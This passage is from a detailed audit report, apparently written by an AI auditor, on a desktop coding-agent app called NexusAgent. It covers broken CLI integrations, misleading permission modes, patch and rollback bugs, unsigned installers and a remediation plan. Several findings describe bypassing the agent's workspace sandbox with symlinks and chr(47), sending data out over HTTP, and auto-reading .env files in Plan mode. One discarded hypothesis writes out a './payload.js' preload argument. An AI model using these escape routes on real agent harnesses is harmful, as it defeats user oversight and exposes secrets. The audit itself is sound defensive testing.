| **Prompt layers contradict each other** | `AGENTIC_SYSTEM_PROMPT` (`prompts.ts:4-26`) instructs `<file_edit>` blocks; `NATIVE_TOOLS_SYSTEM_NOTE` (`useAppStore.ts:156`, appended at `:1424`) says `Do NOT repeat tool-applied file contents inside <file_edit>` — confirmed both present in real HTTP system prompt. |
| **System prompt teaches a patch dialect its own engine rejects** | `useAppStore.ts:155` explicitly instructs `Prefer apply_patch with unified diff hunks (--- a/path, +++ b/path, @@ ... @@)` — yet raw unified diffs from `git diff` fail preflight 100% of the time due to trailing newline → context-line bug (`agentPatch.ts:192`), proven in native E2E. |
| **Write-only capability flags with zero consumers** | `supportsThinking` and `supportsVision` have **zero readers** in `src/components/`, `src/store/`, `src/lib/` (grep verified) — yet `registry.ts` sets `supportsThinking: true` on **13** presets, `supportsVision: true` on 2 adapters (`anthropic.ts`, `gemini.ts`) and `nativeThinking: true` on 8 adapters. `nativeThinking` is read by **no UI component**. `mcpTransportSupported: true` is hardcoded in Rust (`lib.rs:192`) though MCP is stdio-only — and `getRuntimeInfo()` (the only bridge function that exposes it, `tauriBridge.ts:161`) has **zero callers**, so it is read by nothing at all. These flags exist purely to look like a capability model. |
| **Dead feature plumbing pretending to support vision & reasoning controls** | `attachedImages` appears **only** in `src/providers/types.ts` and `src/providers/toolProtocol.ts` — **zero** store/component code ever attaches an image to a user message. There is no image attachment button/path, so `supportsVision: true` and vision request-formatting code are unreachable dead ends. Similarly `reasoningEffort` is read in `openai.ts:82,217` but never assigned anywhere outside its type declaration. |
| **Unsupported `nativeThinking` claim on Gemini** | `gemini.ts:29` sets `nativeThinking: true`, but `generationConfig` (`:67-70`) never sets `thinkingConfig.includeThoughts` (off by default in Gemini API) — dead metadata + missing request feature. |
| **Contradictory safety labels ("Safety theater")** | Identical 4-mode labels (`Plan (read-only)`, `Ask before edits`, `Auto-edit (ask for shell)`, `Full auto (no prompts)`) shown for both Direct API and 7 heterogeneous CLI subprocesses, even where: `ask` never asks (Claude, CodeBuddy, OpenCode, Copilot, Cline); `auto_edit` asks for nothing on edits in Cline or runs local Bash writes without asking in Claude; Copilot `ask` == `plan`; Plan auto-reads `.env` and runs unadvertised read-only shell with symlink escapes; tool description promises `"Commands must stay within the workspace"` (`agentTools.ts:134`) over a trivially bypassable lexical filter. |
| **Sprint-named tests that prove the code passes synthetic inputs while real inputs fail** | Test files literally named `sprint1Safety.test.ts`, `sprint2Cli.test.ts`, `sprint3Providers.test.ts`, `sprint4CliProviders.test.ts`. Patch fixtures built via `.join('\n')` with no trailing newline (`agentCore.test.ts:21-34`) so `apply_patch` tests pass while real `git diff` fails. Codex custom-args unit test (`cli_runner.rs:1791-1806`) asserts args without `exec` as correct, enshrining the bug. CI never runs a binary smoke test against real `codex`, `cline`, or `tauri-plugin-http`, so shipping 4 broken integrations went undetected through 4 tags. |
| **UI copy lying about execution mechanics** | Settings `defaultCmd` for Claude says `(prompt via stdin)` (`SettingsModal.tsx:56`) when default non-Windows small prompts go in `-p <argv>` (`cli_runner.rs:695-710`). Cline Settings hint says `omit for stdin` (`SettingsModal.tsx:87,708`) for the exact mode that fails 100% — plus stray `)` typo in label `"...or omit for stdin)"` (`:708`). Settings shows broken `defaultCmd` strings as authoritative documentation to users. |
| **Stale README left behind by rapid sprints** (`README.md`) | Line 3 & 16 list only `claude`, `codex`, `antigravity` (v0.3.0 has **7** CLIs). Line 7 heading still says `(v0.2.0)`. Line 17 says Login runs `claude login` (code runs `claude auth login` since audit fix — README wrong). Line 19 says codex fallback `codex exec` → `--quiet` (code never uses `--quiet`; variant 2 just drops `--json`, and `--quiet` isn't a `codex exec` flag). Line 22 says `"parallel threads list"` though global single-flight blocks parallel runs. Line 23 describes a `"Unified Agent & Auth Switcher"` with specific labels not in current UI (native screenshot shows per-CLI sidebar cards and model dropdown). Line 27 brags `"IPv6 loopback ::1 are pre-allowed in capabilities and CSP"` — those exact capability entries break every HTTP call in the app, and `::1` is not even in `tauri.conf.json` CSP `connect-src`. Line 39 lists capabilities for `fs` though `fs` plugin was removed in sprint-4. Line 63 omits OpenCode/Copilot/CodeBuddy/Cline from MCP scope description. |
| **Suppressing warnings instead of fixing root causes** | `chunkSizeWarningLimit: 4000` (`vite.config.ts:34`) hides 2.89 MB bundle chunk warning. `.npmrc` `legacy-peer-deps=true` globally disables peer conflict checking (with comment blaming an npm 10 crash while running npm 12 locally / Node 22 CI). CI omits clippy while `cargo clippy -- -D warnings` fails with 7 errors; deprecated `shell().open` left in `lib.rs:440`. |
| **Unpruned dead code in Rust** | `build_cli_arg_variants` (`cli_runner.rs:851`) marked `dead_code` warning (`never used` outside tests) — production uses `build_cli_arg_variants_with_mode`, leaving duplicate wrapper behind to be tested instead. |
| **Version fallback drift** | `vite.config.ts:9` `__APP_VERSION__` fallback `'0.2.0'`, `vitest.config.ts` fallback `'0.2.0'`, `updateCheck.ts` fallback `'0.2.0'` while package/tauri versions are `0.3.0` (works in release because npm sets `npm_package_version`, but stale fallbacks mislabel dev/test version checks). |
| **Brand mimicry + generic Tailwind escape hatches** | Terracotta `#d97757`, cream `#faf9f5`/`#171715`, `Newsreader` serif, `M` monogram in `nexus-icon.svg` (used in titlebar, empty state, favicon) and `icons/128x128.png` — Claude's brand language with an `"M"` logo on a product named NexusAgent. Crash screen (`ErrorBoundary.tsx`) uses generic hardcoded `#171715` and default Tailwind `bg-indigo-500` indigo (not theme token, not brand accent). |
| **Generic error strings replacing real causes** | `updateCheck.ts:37,45` returns `null` for scope errors, TLS errors, and HTTP 403 alike → UI prints `"Could not reach GitHub Releases to check for updates."` `clineCli.ts:111` prints `'Cline CLI reported an error.'` for object errors on successful runs. `cliBridge.ts:275` overwrites parsed root causes with `` `<cli>` exited with code N ``. Store `rejectFileEdit` prints `'Marked proposed edit as rejected'` (`useAppStore.ts:2064`) when it didn't touch disk. |
| **Repo/process-level hallmarks of rapid AI sprint generation** | 19 commits in ~20 hours, 4 release tags within ~20 hours (`v0.1.0` 09:09Z → `v0.3.0` next day 02:33Z), commits literally named `feat(sprint-1/2/3/4)` and `chore(release)`. 83 KB `AUDIT_REPORT.md` (an external AI auditor's report) committed directly into repo root and used as a fix checklist — yet sprint commits claimed fixes (`"shell tool validates commands stay inside the workspace"`, `"enforce CLI permission flags"`) that fail trivial real-world checks (symlinks, `codex exec -a`, `cline --json` stdin, `copilot --yes`). Commit `dd0f7ec` message claims `"no window.confirm"` while two `window.confirm` calls exist (`useAppStore.ts:765`, `SettingsModal.tsx:443`). |

---

# Section 6 — World-Class Comparison: Codex vs Claude Code vs Antigravity (Question 2)

**Verdict: Not comparable to a professional world-class agent product.** NexusAgent currently sits at the level of an ambitious UI shell around model/CLI calls — a useful learning project or prototype, but far below Codex CLI / Claude Code / Antigravity in the dimensions that determine trust, safety, and coding effectiveness.

| Dimension | World-class bar (Codex / Claude Code / Antigravity) | NexusAgent `v0.3.0` (verified) |
|---|---|---|
| **Execution sandbox** | OS-enforced isolation: Codex sandbox policies (`read-only`, `workspace-write`, `danger-full-access`), Claude Code sandboxing/permission rules, Antigravity sandbox/modes. Kernel/OS blocks out-of-workspace writes & network where configured. | Lexical string-token check (`agent_tools.rs:334-345`) wrapping plain `sh -c` / `cmd` (`restrict_to_workspace`). Bypassed live via symlinks and `chr(47)`; exfiltrated data over HTTP [EXECUTED]. `run_command` in Plan auto-executes unadvertised tool name via symlink `cat`. |
| **Permission prompts & headless bridge** | Real interactive permission loop (Claude `control_request`/`can_use_tool` or SDK streaming input, Codex app-server/JSON-RPC approvals, Cline ACP), user answers prompts in UI. Modes behave as labeled. | No approval protocol for CLI subprocesses; stdin closed immediately. `ApprovalModal` works only for 7 built-in API tools + MCP. Labels false on nearly every CLI (`ask` auto-denies; Copilot `ask`=`plan`; Cline `auto_edit` rejects all tools; Claude `auto_edit` runs local shell writes without asking). |
| **Patch/edit semantics** | Battle-tested `apply_patch` grammar (`Add`/`Update`/`Delete`/`Move` with strict context, `\ No newline` handling) or editor tools; atomic write-temp-rename. | Standard `git diff` fails preflight [EXECUTED]; `Add File` on existing file silently splices lines [EXECUTED]; `\ No newline` wrong side strips newline [EXECUTED]; per-file writes use non-atomic `std::fs::write` (`lib.rs:329`); `delete_file` fails on binary/UTF-16 [EXECUTED]; `run_command` edits untracked. |
| **Diff review & undo** | Consistent per-hunk/per-turn review, checkpointing (shadow git or snapshots), reliable revert of creates/edits/deletes, shell side-effect awareness. | Deleted files cannot be reverted/rolled back [EXECUTED]; rollback leaves stale live `Apply` in inspector [EXECUTED]; Accept/Reject status vs disk mismatch [EXECUTED]; `run_command` edits invisible; CLI modified files capped randomly at 12 and pre-dirty snapshots at 30; non-git folders have zero review; porcelain parser corrupts UTF-8 paths [EXECUTED]. |
| **Context & memory engineering** | Persistent tool call/result trajectory, prompt caching, automatic compaction near context limit, subagent isolation, token accounting per turn. | Tool results discarded between user turns [EXECUTED]; attachments re-sent and duplicated every turn; `/compact` cuts arbitrarily, truncates summary to 1,200 chars next CLI turn, clears session ids, and escalates Plan to `auto_edit` on CLIs [EXECUTED]; Anthropic `inputTokens` lost [EXECUTED]; reasoning items dropped on Responses; no auto-compaction. |
| **Concurrency & tool execution** | Parallel read/tool execution, background tasks/subagents, multiple concurrent agent sessions. | Global single-flight `isStreaming` lock — only one run across the whole app [SOURCE]; serial `for ... await` tool loop [SOURCE]; MCP session per server+workspace reused (good) but MCP all classified as shell-risk. |
| **Model breadth & protocol fidelity** | First-party frontier model defaults current to release date, reasoning effort controls, native thinking signature round-trip, multimodal image inputs, complete error/finish-reason handling. | Hardcoded 2025 presets (`claude-sonnet-4-5`, `claude-opus-4-1`, `gpt-4.1`, `o4-mini`, `gemini-2.5-pro/flash` — repo timestamp Dec 2026, while vendor release notes as of 2026-12-26 already list newer frontier generations; model discovery via `/models` exists for OpenAI-compatible, Anthropic and Gemini: `openai.ts:41`, `anthropic.ts:246-261`, `gemini.ts:197-208`); vision flags exist but image input UI nonexistent; `reasoningEffort` never wired; clean-EOF and `response.failed` treated as success [EXECUTED]; Gemini `MAX_TOKENS` truncation not surfaced. |
| **MCP integration** | stdio + remote HTTP/SSE transports, OAuth, per-tool permissions, MCP exposed across supported agents, `readOnlyHint` respected. | stdio only; only Claude CLI gets MCP config (other 6 CLIs get none); all MCP tools risk `'command'` (blocked in Plan, prompts in auto_edit, "Always" grants whole server incl. write tools); base64 MCP images uncapped [EXECUTED]. |
| **Security & secrets hygiene** | Signed binaries with provenance, minimal capabilities, CSP + origin isolation, secrets in OS keychain. | Secrets handling itself is good (`apiKey` stripped from JSON, OS Credential Manager/libsecret) and artifact iframe isolation is well-designed. But unsigned NSIS `.exe` [EXECUTED], broad `https://*` HTTP scope + `connect-src https:`, broken scope config, lexical shell sandbox, no LICENSE. |
| **Testing & release quality gates** | E2E integration tests running real binaries against mock/real backends, component tests, signed/notarized installers, offline-capable WebView2 handling, human-written release notes. | 74 pure unit tests + 30 Rust unit tests, zero component/E2E tests, CI never runs binary or real CLIs; clippy fails `-D warnings`; unsigned Windows-only NSIS requiring internet WebView2 bootstrapper; auto-generated changelog-only release notes; no LICENSE; no macOS/Linux builds despite cross-platform claims. |

---

# Section 7 — Release Packaging, Installer, Security Supply Chain & Legal

1. **Windows installer is unsigned — proven on the actual released `v0.3.0` binary [EXECUTED]:**
   - Ran `osslsigncode verify NexusAgent_0.3.0_x64-setup.exe` → `No signature found`, `Unable to extract existing signature`, `Failed`. (Also printed `Warning: invalid PE checksum` — PE header checksum `0` vs calculated `005295C2`; PE checksum `0` alone is normal for unsigned user-mode Windows binaries and ignored by Windows for non-kernel files, so the finding is **lack of Authenticode signature**, not checksum corruption.)
   - Neither `tauri.conf.json` (`bundle.windows` absent; `signCommand`/`certificateThumbprint` none) nor `.github/workflows/build-windows.yml` performs code signing. Result: Windows SmartScreen / reputation block ("Windows protected your PC") and no publisher identity verification on a tool that runs shell commands and edits code on users' machines.
2. **Only Windows `.exe` published; macOS & Linux unsupported as downloads [EXECUTED]:**
   - `build-windows.yml:14` runs only on `windows-latest`, `:39` builds `--bundles nsis`. All 4 GitHub releases contain only `*_x64-setup.exe` (+ `.sha256` on v0.3.0 only).
   - Yet repo contains full macOS/Linux code paths (`security` CLI keychain, terminal emulators, `sh -c`) and README presents cross-platform CLI/login features without clearly stating in the top section that **only Windows installers are published** (Linux/macOS users must build from source and install Rust/WebKitGTK/libsecret tooling themselves).
3. **WebView2 runtime not bundled — offline installation fails without internet [EXECUTED `7z` + SOURCE]:**
   - Extracted installer contains `nexus-agent.exe` (19,460,096 bytes uncompressed) and NSIS plugin DLLs (`NSISdl.dll`, `nsis_tauri_utils.dll`, etc.) — no WebView2 Evergreen Standalone installer.
   - `tauri.conf.json` sets no `bundle.windows.webviewInstallMode`; verified `tauri-utils` source default `impl Default for WebviewInstallMode` = `DownloadBootstrapper { silent: true }` → downloads WebView2 bootstrapper over network at install time (fine on Win11/most Win10 which already have WebView2; fails on offline/restricted enterprise machines without WebView2). `allow_downgrades` defaults to `true` (`tauri-utils` config default, not overridden) — older versions can overwrite newer ones.
4. **No real auto-updater [SOURCE]:**
   - `tauri-plugin-updater` is **not** in `Cargo.toml` or `package.json` and has no signing pubkey in `tauri.conf.json`. `"Check for updates"` only queries GitHub's latest release API and offers to open the release page in browser (`SettingsModal.tsx:275-283`) — user must manually download, run installer, and bypass SmartScreen each release. Release is also currently broken by P0-1 scope error.
5. **Release notes are auto-generated changelog links only [EXECUTED API]:**
   - `v0.3.0` release body is literally just `**Full Changelog**: https://github.com/Fullclip634/NexusAgent/compare/v0.2.1...v0.3.0` (`build-windows.yml:65` `generate_release_notes: true` with zero manual notes).
   - No prerequisites listed (WebView2 requirement, supported CLI versions — which are critical because Codex 0.180 and Cline 3.0.77 flags break wrappers), no SmartScreen unsigned-app guidance, no known limitations (e.g. MCP stdio-only), no upgrade/migration notes, no Linux/macOS notes. Download counts remain tiny (`v0.3.0` exe 2 downloads at check; earlier tags 2–3).
6. **No software license — legally unusable as open source [EXECUTED API & git]:**
   - `git ls-files | grep -i license` → none; GitHub API `license: null`. Under copyright law, publishing code publicly without a license grants no right to use, modify, or redistribute it. Also `README.md` says nothing about licensing.
   - Repo governance: `main` branch unprotected (`protected: false`), no CI status required for direct pushes, 18/19 commits unsigned, tag annotations/releases unsigned (provenance attestations absent). Only **one** PR exists (#1, merged `2026-12-25T06:34:27Z`); the four sprint commits (`e646426`, `ffc6ee1`, `69b8fe1`, `dd0f7ec`) were pushed directly to `main` with no review, and no branch protection prevents force-push/release replacement.
7. **Signing/updates vs claims:** `README.md` makes no explicit signed-binary claim, and the committed `AUDIT_REPORT.md` (P0-12) already flagged unsigned release — **v0.3.0 did not fix it** (`build-windows.yml` adds SHA-256 checksum generation at `:41-47`, which protects download integrity against mirror corruption only if users verify hashes, not publisher authenticity, since the `.sha256` sits on the same GitHub release).

---

# Section 8 — Cross-Check of the Committed `AUDIT_REPORT.md` (v0.2.1) & Discarded False Positives

Because the user explicitly instructed **"do not believe in md files"**, I independently checked the repo's own prior audit document (`AUDIT_REPORT.md`, written against `v0.2.1` commit `a55e1be` and committed in `6e00aeb`/`dcec64a`). Some of its P0s were fixed in v0.3.0 sprints; others persist in new forms. I also discarded several hypotheses during my own testing when evidence contradicted them.

## 8.1 Prior `AUDIT_REPORT.md` P0s — Status on `3e94d29` (`v0.3.0`)

| Prior `AUDIT_REPORT.md` item (v0.2.1) | Independent status on `v0.3.0` |
|---|---|
| **P0-1** Live HTML artifact preview JS blocked by CSP in `srcDoc` | **FIXED [EXECUTED native].** Custom `artifact:` protocol + `connect-src 'none'` CSP (`artifact_preview.rs:16`) + `sandbox="allow-scripts"`. Inline JS ran and real mouse click worked. |
| **P0-2** Plan mode ignored by CLI wrappers (no permission passed) | **PARTIALLY FIXED [SOURCE + EXECUTED].** Normal CLI sends now pass `permissionMode` (`useAppStore.ts:1296`) into Rust CLI flags (`permissionMode` at `:1296` verified; OpenCode removes bash/write in plan [EXECUTED]). **But** flags don't deliver labeled semantics on headless CLIs, and **`/compact` still omits `permissionMode` → escalates to `auto_edit`** [EXECUTED Vitest]. |
| **P0-3** Codex CLI wrapper flags broken for real editing | **STILL BROKEN (different flag) [EXECUTED].** Now fails for *every* non-resume run on `-a` (`unexpected argument '-a' found`, rc=2). |
| **P0-4** Antigravity searches wrong binary name | **FIXED IN SOURCE [SOURCE]** (`default_bin: "agy"` + alias `"antigravity"`, `cli_runner.rs:109,249`). Runtime still `[UNVERIFIED]` because `agy` binary unavailable. |
| **P0-5** Claude Login runs `claude login` instead of `claude auth login` | **FIXED [EXECUTED].** `login_args: &["auth", "login"]` (`cli_runner.rs:98`), real `claude auth login --help` rc=0. **README line 17 now stale** and still claims `claude login`. |
| **P0-6** Windows shell tool corrupts quoted commands | **CHANGED IN SOURCE, [UNVERIFIED] locally.** Now `cmd /d /s /c "<raw>"` via `raw_arg` (`agent_tools.rs:395-404`) + `b7414ad` shell cancellation fix. CI `cargo test` on `windows-latest` passed. Cannot verify real Windows `cmd.exe` quoting behavior without Windows host. |
| **P0-7** `apply_patch` loses same-file edits & not atomic | **PARTIALLY FIXED, NEW BUGS FOUND [EXECUTED].** Multi-section same-file accumulation (`st.working`) and compensating batch rollback on write error (`agentTools.ts:415-433`) added. **Still** non-atomic `std::fs::write` per file (`lib.rs:329`), plus **newly verified**: raw `git diff` fails on trailing newline, `Add File` on existing file corrupts/splices, `\ No newline` marker mishandled. |
| **P0-8** Diff review / Keep / Revert / Rollback corrupt or misstate | **STILL PRESENT in specific paths [EXECUTED].** Normal non-deleted file rollback works (native verified), but deleted-file rollback/reject broken, Accept-then-Reject non-CLI misstates disk, stale inspector `Apply` after rollback, `run_command` edits untracked, CLI 12/30 random caps. Mislabel `"Files Modified by CLI"` fixed → now `'Files Modified by Agent Tools'` (`MessageItem.tsx:283`, rendered uppercase via CSS so native `innerText` reads `FILES MODIFIED BY AGENT TOOLS`, verified). |
| **P0-9** Claude parser drops JSON answers & no partial chunks | **MOSTLY FIXED [EXECUTED/SOURCE].** `--include-partial-messages` passed (`cli_runner.rs:700`) and `stream_event` `text_delta` streamed (`claudeCli.ts:118-128`); real Claude binary streamed text in tests. Remaining: permission denials/tool results hidden, specific error text overwritten on exit≠0. |
| **P0-10** MCP session cache crosses workspaces; tool images dropped | **PARTIALLY FIXED [SOURCE + EXECUTED].** Session keys now canonicalize workspace (`mcp_client.rs:20-42`); MCP images now forwarded — **but base64 size is uncapped** [EXECUTED Vitest], all MCP tools still risk `'command'`. |
| **P0-11** Direct API protocol fidelity & hidden errors | **STILL BROKEN — and worse at the transport root [EXECUTED].** All direct API HTTP fails at Tauri scope deserialization (P0-1) before reaching adapters. Beyond that, Anthropic `inputTokens` loss, clean-EOF-as-done, `response.failed` ignored, fallback bypass on SSE error chunks verified. |
| **P0-12** Release unsigned & pipeline not hardened | **STILL UNFIXED for signing [EXECUTED `osslsigncode`].** Checksum `.sha256` added on v0.3.0; no Authenticode signature, still Windows-only, release notes auto-generated only. |

Also verified fixed since v0.2.1 (so not repeated as current bugs): `plugin-fs` removed (`Cargo.toml`, `package.json`, capabilities); `parseMcpToolCalls`/`buildMcpToolsPrompt` dead XML functions removed (`grep` zero matches); `inCodexBlock` dead variable removed; `Codex / OpenAI` and `Antigravity / Gemini` product-name conflation fixed (`displayName` now `OpenAI (API)`, etc.); auto-scroll hijack fixed (`nearBottomRef` 96 px threshold); two-step inline thread delete added; keyboard `focus-visible`/`focus-within` opacity classes added; Anthropic native `thinking` request + signed `thinkingBlocks` tool-round replay added.

## 8.2 False Positives Deliberately Discarded During This Audit

To guarantee "proof over confidence," these hypotheses were tested and **rejected** — they are **not** claimed as bugs:

1. **`node -v -r ./payload.js` Plan-mode RCE** — Node exits on `-v` before loading `--require` preload. Verified by execution: payload did **not** run. Discarded.
2. **Missing User-Agent causing GitHub update-check HTTP 403** — `curl -H "User-Agent:"` does get 403 from GitHub, but `tauri-plugin-http-2.10.0/src/commands.rs:496-497` explicitly appends default `User-Agent: tauri-plugin-http/2.10.0` when absent. False lead discarded.
3. **Anthropic `nativeThinking: true` without `thinking` request parameter** — true in v0.2.1, **false in v0.3.0**: `anthropic.ts:21-41,96-97` builds and sends `body.thinking` and replays signed `thinkingBlocks`. Discarded.
4. **Windows `CredentialW` FFI struct layout broken** — inspected `keyring_store.rs:122-146` field-by-field (`#[repr(C)]` alignment on x64 matches Win32 `CREDENTIALW`, `CRED_TYPE_GENERIC=1`, `CRED_PERSIST_LOCAL_MACHINE=2`, `MAX_BLOB_BYTES=2560` all correct). No defect claimed.
5. **MCP `npx` fails on Windows because `.cmd` not handled** — `resolve_binary` uses `PATHEXT` and `configure_command` wraps `.cmd` via `cmd /C` (`cli_runner.rs:148,266-270`) and `mcp_client.rs:264` uses both. Spawn not executed on Windows, but source handles `.cmd`; defect claim discarded.
6. **Monaco inline diff `w:40` original editor width means broken layout** — DOM measurement in inline diff (`renderSideBySide: false`) reflects Monaco's inline-diff gutter/original-line-number column behavior, and diff content rendered. Discarded as layout bug.
7. **Settings modal z-index/backdrop stacking broken (iframe showing through)** — CSS is `fixed inset-0 z-50` with opaque `--bg-elevated`; observed compositing anomaly is Xvfb software-GL screenshot artifact. Discarded.
8. **Prior audit observations treated as non-bugs:** `database is locked` and a Cline 1183-iteration loop seen in earlier testing were traced to test-harness concurrency/state setup, not reported as product bugs (carried over as false-positive exclusions from earlier test runs).
9. **Claude `--permission-mode default` reported as invalid flag** — real `claude` 2.1.358 accepts `default` (undocumented alias for `manual`). Discarded; only its **auto-deny behavior in `-p` headless mode** is reported.

---

# Section 9 — What Remains Unverified (Explicit Boundaries)

- Real **paid API model quality, model choices, latency, and token costs** with Anthropic/OpenAI/Gemini/DeepSeek live keys `[UNVERIFIED]`. (Protocol and store handling of responses were tested with controlled real HTTP/SSE streams.)
- **Windows `.exe` GUI runtime** (WebView2 rendering, Windows Credential Manager write/read calls against real `advapi32`, Windows `cmd.exe` shell quoting, `cmd /C` Copilot `.cmd` prompt metacharacter splitting on a real Windows host, Windows terminal login launcher `cmd /C start "" cmd /K ...`) `[SOURCE]` only, or `[UNVERIFIED]` where runtime-dependent. CI `windows-latest` compiles and runs `cargo test` and builds NSIS, which proves compilation and pure/unit test success, not interactive GUI or CLI end-to-end behavior.
- **Antigravity (`agy`) CLI** flags, NDJSON protocol, `--conversation` resume, and `agy login` `[UNVERIFIED]` (binary unavailable).
- **Live authenticated subscription runs** of Claude Code against real `api.anthropic.com`, Codex against real `api.openai.com` (Codex 0.180 ignored `OPENAI_BASE_URL` for built-in provider and connected to `wss://api.openai.com/v1/responses`, so only flag-parse/launch behavior was proven), Copilot against real GitHub auth, OpenCode against real provider auth `[UNVERIFIED]`. Local fake model servers verify Nexus's side of flags, env vars, stdin, streaming, and permission enforcement.

---

# Section 10 — Release Readiness Verdict & Prioritized Remediation Plan

**Is NexusAgent 100% ready to release and use? NO.**
- It is **not ready for public release** as `v0.3.0` (and should be marked clearly as an alpha/prototype if shared, with broken features disabled).
- It is **not safe for unsupervised use on valuable repositories** even after local workarounds, because Plan mode is not a containment boundary and rollback/revert can leave unwanted changes behind.



### Minimum ordered work required before a credible public beta / release candidate

1. **Fix and CI-test capability scopes (unblocks all Direct API + Update Check):**
   - Remove invalid `http://[::1]:*` entries from `src-tauri/capabilities/default.json` (or express valid IPv6 loopback patterns validated against `tauri-plugin-http`'s exact `urlpattern` parser).
   - Add a Rust unit test that loads `capabilities/default.json` and validates every `http` allow URL against the same URLPattern parser `tauri-plugin-http` uses.
   - Add a real binary smoke test in CI (launch built Tauri app under Xvfb on Linux with WebKitGTK or WebView2 on Windows, call `apiFetch` against a local loopback server and assert a 200 response).
2. **Fix or temporarily disable broken CLI integrations until verified against real binaries:**
   - **Codex:** remove `-a` from `codex exec` args; use supported `codex exec` approval/config flags for 0.180+ (`codex exec --help` in 0.180 shows `-s` sandbox and config overrides — verify exact supported approval flag on target versions or pin supported version range and test in CI). Include `exec` subcommand automatically on custom args overrides when omitted.
   - **Cline:** pass prompt as positional argument (`cline --json --auto-approve ... "{{prompt}}"` via safe non-shell argv on non-`.cmd`, or use Cline's supported headless/SDK/ACP interface — Cline has `--acp`); do not default to piped stdin in `--json` mode; fix parser fallthrough so `hook_event`/`iteration_start` never emit into chat text; handle object `event.error` and array tool outputs properly; separate `auto_edit` from `ask`.
   - **Copilot:** remove non-existent `--yes` (use `--allow-all` / `--allow-all-tools` appropriately per mode), remove nonexistent `edit` rule kind (use documented `write` and `shell` kinds from `copilot help permissions`), and never label Copilot `ask` "Ask before edits" when it maps to hard `--deny-tool` (relabel per-provider modes or disable unsupported modes in UI).
   - **Verify `agy` against real Antigravity CLI binary** in CI or disable Antigravity card until tested.
3. **Make permission labels honest and bridge real CLI approvals:**
   - For headless CLI providers, display **actual effective behavior per provider** (e.g., `"Non-interactive: unapproved tools are denied"`) instead of `"Ask before edits"`. Do not offer modes that cannot work headless.
   - To support real "Ask" modes, integrate native approval protocols (`claude -p --input-format stream-json` bidirectional control protocol / SDK, Codex app-server JSON-RPC approvals, ACP where supported) instead of closing stdin. `/compact` must pass `permissionMode` explicitly (use read-only/plan or restrict to summarizing without tools).
4. **Replace lexical shell "containment" with honest scoping or OS sandboxing:**
   - If shipping `restrictToWorkspace`, block symlink escapes on resolved paths for auto-approved read commands (or stop auto-approving `cat`/`head`/`grep` on relative paths that resolve outside workspace via canonicalization) and state plainly in tool description that `run_command` is not sandboxed.
   - Fix Plan tool-loop enforcement (`executeAgentTool` must reject tool names not in the mode's allowed set before risk classification).
   - Protect `.env`/secret files from auto-read in Plan/auto modes (or require explicit user consent for `.env*` paths).
   - Separate `delete_file` grant key from `write_file`/`apply_patch`; honor MCP `readOnlyHint` or per-tool grants instead of whole-server session grants.
5. **Repair patch, diff review & rollback integrity:**
   - Fix `agentPatch.ts` empty-line parsing so a trailing `\n` (or EOF without newline) is not turned into a phantom empty context line; handle `\ No newline at end of file` per-line-side (`oldNoNewline` vs `newNoNewline`).
   - Reject `Add File` when target exists (`agentTools.ts` must preserve `fp.operation`, not force `'update'`).
   - Write files atomically via temp-file + rename in Rust (`write_workspace_file_safe` / `revert_workspace_file`); support UTF-16LE/BE decoding for text reads (or BOM detection) so Windows PowerShell outputs are readable; let `delete_file` delete binaries without UTF-8 pre-read; snapshot workspace or hash changes from `run_command` if rollback claims to cover a turn.
   - Fix deleted-file revert/rollback (`currentDisk === null` handling vs `isNew`), sync `inspector` state in `rollbackTurn` (or close/update open diff for affected files), disable `Reject` once accepted (or make Reject actually restore disk consistently for both card types).
   - Make `extractFileEdits` for batch Accept/Reject use the exact same `isStreaming` state as rendering so invisible blocks can never be written.
   - Use `git status --porcelain -z -uall` and parse NUL-separated C-unquoted paths; raise/remove random HashMap caps (sort deterministically before any cap, never drop dirty snapshots silently) and represent truncation as structured UI warning; extend tracking or explicit warning for non-git folders.
6. **Fix thread/workspace/persistence correctness & context management:**
   - Update `workspacePath` (and persist it) inside `deleteThread` and prefer `activeThread.workspacePath` in `hydrate` and `sendMessage` tool contexts. Disable thread switch/delete/workspace switch during active runs, or prompt and abort the run cleanly.
   - Serialize persistence writes through a single promise queue (`writeChain = writeChain.then(...)`) and strip/compact stored file snapshots from persisted JSON (keep hashes/paths in thread state, fetch full diffs on demand).
   - Preserve structured tool call/result history across turns (or maintain per-thread context transcript separate from display Markdown), deduplicate attachments between system prompt and user messages, cap attachment sizes/counts and MCP base64 image sizes.
   - Merge Anthropic usage chunks (`{...prev, ...next}`) and sum per-turn token usage; detect missing `finish_reason`/`message_stop` and `response.failed`/`response.incomplete` as incomplete/failed runs rather than clean `done`.
   - Fix `compactActiveThread` to pass `permissionMode`, cut on turn boundaries, and stop truncating summaries to 1,200 chars for stateless CLI providers.
7. **Clean up slop, dependencies, tests & release hygiene before claiming production:**
   - Remove dead capability flags or wire them to real UI controls (`supportsThinking`, `supportsVision`, `nativeThinking`, `mcpTransportSupported`); implement real user image attachment or remove `attachedImages` dead code and vision claims; wire `reasoningEffort` UI or remove field.
   - Resolve prompt contradiction (choose either native tools with review-only `alreadyOnDisk` diffs OR `<file_edit>` proposals per mode, not contradictory system instructions).
   - Update `README.md` to match `v0.3.0` reality (7 CLIs, real login commands, real fallback flags, remove `::1`/`fs`/parallel-switcher false claims, state Windows-only installer status and prerequisites). Replace `SettingsModal` `defaultCmd` strings with values generated from the same Rust function that builds real args (single source of truth).
   - Replace `window.confirm` with inline/custom dialogs or update commit claims; add modal focus trap + initial focus + restore focus on close; block `Not Found` flash with `isDetectingClis` loading state; add `aria-expanded`/Escape/arrow navigation on popovers; add core global keyboard shortcuts; fix `ErrorBoundary` to use theme variables and brand accent; fix `"M"` monogram to `"N"` (or intentional logo mark) and differentiate brand palette from Claude's signature terracotta/Newsreader combination.
   - Add ESLint + clippy (`-D warnings`) to CI; add React Testing Library component tests for diff cards/inspector/modals and Playwright or Tauri WebDriver E2E tests running the **real packaged app** against **real official CLI binaries** (flag-level and fake-server runs) and `tauri-plugin-http` loopback HTTP. Lower `chunkSizeWarningLimit` or split Monaco languages properly (import only needed Monarch grammars rather than 80+).
   - **Add a LICENSE file** (MIT/Apache-2.0/proprietary — decide explicitly), sign Windows builds with an Authenticode certificate (or publish clear unsigned-alpha warnings), consider `embedBootstrapper`/`offlineInstaller` WebView2 mode or document internet requirement, protect `main` branch, sign release tags, write real human release notes with prerequisites and known limitations, and ship macOS/Linux builds only after they are actually tested.

---

## Appendix A — Reproduction Recipes (Copy-Paste)

### 1. Direct API scope failure (any `v0.1.0`–`v0.3.0` build)
```bash
# Build production frontend & debug Tauri binary (Linux example)
npm ci
CARGO_BUILD_JOBS=2 npx tauri build --debug --no-bundle
